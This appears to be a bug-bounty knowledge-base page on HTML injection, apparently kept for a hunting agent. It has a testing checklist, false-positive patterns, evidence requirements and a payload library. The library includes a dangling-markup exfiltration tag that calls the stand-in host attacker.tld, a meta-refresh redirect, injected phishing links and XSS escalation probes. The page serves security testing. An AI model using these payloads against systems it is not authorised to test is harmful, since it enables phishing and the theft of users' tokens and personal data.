# HTML Injection — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus (hunt-html-injection) + writeups corpus. Reference
> material only — NOT a confirmed finding. Promote any specific instance through the normal
> Exploitability Gate (AGENTS.md §10) before reporting. Companion to `memory/targets/xss.md` —
> escalate here once script execution is possible.

## Attacker Model

User input is rendered as raw HTML without escaping, but no JavaScript execution is required for
impact — injecting `<b>`, `<h1>`, `<a>`, `<img>`, or `<form>` is sufficient. Lower severity than
XSS standalone, but it enables phishing (injected login forms / links), UI defacement, redirects,
and — via dangling markup — exfiltration of content that follows the injection point even when
`<script>` and event handlers are fully filtered. Treat it as the WAF-evasion stepping stone to
XSS: if `<b>` gets through where `<script>` is blocked, escalate immediately.

## Testing Checklist

1. Map every reflected/stored input that renders in an HTML context: search boxes, comments,
   feedback/reviews, profile fields (name/bio/username), error messages (`?error=`, `?message=`),
   contact-form subject/body, admin-visible fields (ticket titles, usernames shown in logs).
2. Inject a basic tag with a unique canary: `<b>CANARY</b>` or `"><b>CANARY</b>`. Proof is literal
   `<b>CANARY` in the response — not `&lt;b&gt;CANARY&lt;/b&gt;`.
3. If `<b>` is filtered, rotate tag types: `<h1>CANARY</h1>`, `<img src=x onerror=CANARY>`
   (attribute context), `<a href="https://attacker.com">click</a>` (direct phishing proof).
4. For stored injection: submit to the storage endpoint, then GET the rendering page and check for
   unescaped tags there — the storage response itself may be correctly encoded while the later
   render is not.
5. Escalate immediately: if a non-script tag lands unescaped, try `<script>alert(1)</script>` on
   the same field — the same missing sanitizer often allows full XSS, not just markup injection.
6. Always also check: (a) dangling-markup capture, (b) the email/notification rendering path, not
   just the web UI — see below, both are commonly missed.

## Technique / Payload Library

**Basic tag injection:**
```
<b>CANARY</b>
"><b>CANARY</b>
<h1>CANARY</h1>
<img src=x onerror=CANARY>
<a href="https://attacker.com">click</a>
```

**Dangling-markup exfiltration** — works even when `<script>` and every event handler is stripped,
as long as a raw `<` survives. Inject an *unterminated* tag:
```
<img src='//attacker.tld/log?html=
```
No closing quote or `>`. The browser treats everything up to the next literal `'` in the page as
part of the URL — leaking any CSRF token, secret, or PII that is rendered after the injection
point straight to the attacker's log. This is frequently the ONLY viable vector when full XSS is
blocked but raw angle brackets are not.

**Email/notification-context injection** — a field reflected unescaped into a transactional email
(signup confirmation, admin alert, support-chat transcript) renders injected `<a>`/`<img>`/dangling
markup in the **recipient's inbox** — an audience the web UI's own CSP/sanitizer can't reach, and
often the only place unfiltered HTML renders at all. Inject into name/subject/comment fields that
feed a notification email, then read the raw email source (not the web page). Disclosed class
references: hackerone.com/reports/1935628, hackerone.com/reports/3556892.

**Redirect via injected meta-refresh:**
```
<meta http-equiv="refresh" content="0;url=https://attacker.com">
```

## Known False-Positive Patterns

- Response shows `&lt;b&gt;CANARY&lt;/b&gt;` — this is correct HTML-encoding, not a finding.
- A WAF blocking `<script>` while passing `<b>`/`<img>` is not "safe" — it's a half-measure; this
  is itself the signal to escalate to XSS payloads, not a reason to stop at HTML injection.
- Dangling-markup PoC that doesn't actually demonstrate captured content (just an injected tag with
  no proof of what text landed in the exfil URL) is informational only — capture the real leaked
  value via an OOB listener before claiming impact.

## Evidence Requirements

- Request with payload + response showing the unescaped tag (raw `<`, not `&lt;`).
- For phishing impact: screenshot or HTML showing the injected form/link rendered as it would
  appear to a victim.
- For dangling-markup: OOB log entry showing the actual captured trailing content (token/PII), not
  just that the tag was injected.
- For email-context: the raw email source (not a screenshot of a mail client) showing the
  unescaped markup.

## Related Writeups

- `writeups/processed/cross-site-scripting-xss-html-injection-to-xss.md` — HTML injection escalated
  to full XSS on the same field once a second bypass was found; always re-test after an initial
  HTML-injection win.
- `writeups/processed/cross-site-scripting-xss-tricky-html-injection-and-possible-xss-in-sms-be-vip.twitter.com.md`
- `writeups/processed/cross-site-request-forgery-csrf-chain-the-vulnerabilities-and-take-your-report-i.md`
  — CSRF chained into HTML injection for a combined-impact report.

## Sources

- `D:\Dev\HUNTING\skills2\skills2\hunt-html-injection\SKILL.md`
